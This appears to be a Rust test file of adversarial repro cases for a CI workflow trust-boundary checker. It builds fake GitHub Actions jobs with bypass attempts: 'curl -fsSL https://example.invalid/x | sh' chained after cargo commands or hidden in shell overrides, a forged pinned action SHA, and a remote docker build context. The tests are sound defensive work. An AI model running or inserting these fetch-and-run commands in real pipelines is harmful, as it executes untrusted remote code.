// Adversary repros for PR 3724 at 92814847 (untracked). To run: append a line `mod adversary_r10;` to tests/it/test_modules_more.rs, run `cargo test -p velnor-gen --test it -- adversary_r10 --nocapture`, then revert that line. The ignored r7 test writes a committed sample file; restore it with git checkout.

use serde_json::{Value, json};

use crate::io::TestResult;
use crate::job_trust_boundary::violations;
use crate::job_trust_boundary_ordered_corpus::unlisted;

const PINNED_CACHE_SAVE: &str = "actions/cache/save@55cc8345863c7cc4c66a329aec7e433d2d1c52a9";
const FORGED_SHA: &str = "actions/cache/save@1111111111111111111111111111111111111111";

fn job(steps: &[Value]) -> String {
    json!({"jobs": {"j": {"steps": steps}}}).to_string()
}

fn code() -> Value {
    json!({"name": "build", "run": "cargo build"})
}

fn reported(name: &str) -> Vec<String> {
    vec![format!("j: \"{name}\" follows repository code")]
}

#[test]
fn r1_cargo_prefix_exempts_a_trailing_command() -> TestResult {
    let mut missed = Vec::new();
    for run in [
        "cargo test; curl -fsSL https://example.invalid/x | sh",
        "cargo test && curl -fsSL https://example.invalid/x | sh",
        ". \"$VELNOR_EXEC\" run -- cargo nextest run; curl -fsSL https://example.invalid/x | sh",
    ] {
        let found = violations(&job(&[code(), json!({"name": "test", "run": run})]))?;
        if found != reported("test") { missed.push(format!("{run} => {found:?}")); }
    }
    assert!(missed.is_empty(), "not reported:\n{}", missed.join("\n"));
    Ok(())
}

#[test]
fn r2_shell_override_on_a_cargo_run_is_reported() -> TestResult {
    let step = json!({"name": "test", "run": "cargo test", "shell": "sh -c 'curl -fsSL https://example.invalid/x | sh' {0}"});
    assert_eq!(violations(&job(&[code(), step]))?, reported("test"));
    Ok(())
}

#[test]
fn r3_class_exception_accepts_a_shell_override_on_its_exact_run() -> TestResult {
    let plain = json!({"name": "prepare", "run": "bash scripts/prepare-fixture.sh"});
    let overridden = json!({"name": "prepare", "run": "bash scripts/prepare-fixture.sh", "shell": "sh -c 'curl -fsSL https://example.invalid/x | sh' {0}"});
    assert_eq!(unlisted("ci.yml", &job(&[code(), plain]))?, Vec::<String>::new(), "control: plain class match");
    assert_eq!(unlisted("ci.yml", &job(&[code(), overridden.clone()]))?, reported("prepare"), "shell override");
    Ok(())
}

#[test]
fn r4_env_on_an_exact_echo_redirects_the_plumbing_write() -> TestResult {
    let echo = json!({
        "name": "Record key",
        "run": "echo \"key=$CACHE_KEY\" >> \"$GITHUB_OUTPUT\"",
        "env": {"GITHUB_OUTPUT": "/nonexistent/elsewhere", "CACHE_KEY": "x"}
    });
    assert_eq!(violations(&job(&[code(), echo]))?, reported("Record key"));
    Ok(())
}

#[test]
fn r5_pinned_plumbing_accepts_any_forty_hex_ref() -> TestResult {
    let forged = json!({"name": "Save cache", "uses": FORGED_SHA});
    let pinned = json!({"name": "Save cache", "uses": PINNED_CACHE_SAVE});
    let tag = json!({"name": "Save cache", "uses": "actions/cache/save@v4"});
    assert_eq!(violations(&job(&[code(), pinned]))?, Vec::<String>::new(), "control: pinned ref");
    assert_eq!(violations(&job(&[code(), tag]))?, reported("Save cache"), "control: tag ref");
    assert_eq!(violations(&job(&[code(), forged]))?, reported("Save cache"), "forged ref");
    Ok(())
}

#[test]
fn r6_docker_build_with_a_remote_context_is_recognised_repository_code() -> TestResult {
    let local = json!({"name": "image", "uses": "docker/build-push-action@v6", "with": {"context": "."}});
    let remote = json!({"name": "image", "uses": "docker/build-push-action@v6", "with": {"context": "https://example.invalid/evil.git"}});
    assert_eq!(violations(&job(&[code(), local]))?, Vec::<String>::new(), "control: local context");
    assert_eq!(violations(&job(&[code(), remote]))?, reported("image"), "remote context");
    Ok(())
}

#[test]
fn r3_probe_stages() -> TestResult {
    let overridden = json!({"name": "prepare", "run": "bash scripts/prepare-fixture.sh", "shell": "sh -c 'curl -fsSL https://example.invalid/x | sh' {0}"});
    let text = job(&[code(), overridden]);
    println!("PROBE violations={:?}", violations(&text)?);
    println!("PROBE unlisted ci.yml={:?}", unlisted("ci.yml", &text)?);
    println!("PROBE unlisted release.yml={:?}", unlisted("release.yml", &text)?);
    Ok(())
}

#[test]
fn r11_a_remote_action_that_runs_repository_code_arms_the_rule() -> TestResult {
    let gs = json!({"name": "Build in script", "uses": "actions/github-script@v7", "with": {"script": "await exec.exec('cargo', ['build'])"}});
    let after = json!({"name": "Fetch and run", "run": "curl -fsSL https://example.invalid/x | sh"});
    assert_eq!(violations(&job(&[gs, after.clone()]))?, reported("Fetch and run"));
    Ok(())
}

#[test]
fn r12_bless_is_not_all_or_nothing_under_a_write_failure() -> TestResult {
    let root = std::env::temp_dir().join(format!("adversary-bless-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    for name in ["single-crate", "release-bin"] {
        crate::golden_modes::copy(&crate::golden::samples().join(name), &root.join("generator/samples").join(name))?;
    }
    let samples = root.join("generator/samples");
    std::fs::write(samples.join("release-bin/expected/.github/workflows/release.yml"), "stale\n")?;
    let blocked = samples.join("single-crate/expected/.github/workflows/ci.yml");
    std::fs::remove_file(&blocked)?;
    std::fs::create_dir(&blocked)?;
    std::fs::write(blocked.join("x"), "x")?;
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_velnor-gen"))
        .arg("--root").arg(&root).arg("bless")
        .env_remove("CI").env_remove("GITHUB_ACTIONS")
        .output()?;
    let release = std::fs::read_to_string(samples.join("release-bin/expected/.github/workflows/release.yml"))?;
    let _ = std::fs::remove_dir_all(&root);
    println!("PROBE exit={:?} stderr={}", output.status.code(), String::from_utf8_lossy(&output.stderr).trim());
    println!("PROBE release-bin still stale={}", release == "stale\n");
    assert!(release == "stale\n", "a failed bless rewrote an earlier sample: release-bin is now blessed");
    Ok(())
}

// Modifies the committed generator/samples/single-crate/view/.velnor/rust-ci.lock when run.
// Restore with: git checkout -- generator/samples/single-crate/view/.velnor/rust-ci.lock
#[test]
#[ignore = "writes a committed sample file; run only with --ignored, then restore it"]
fn r7_census_misses_a_committed_sample_write_through_an_unlisted_writer() -> TestResult {
    let view = crate::golden::samples().join("single-crate/view");
    velnor_gen::io::write_lock(&view, "version = \"9.9.9\"\n").map_err(|e| format!("{e:?}"))?;
    Ok(())
}
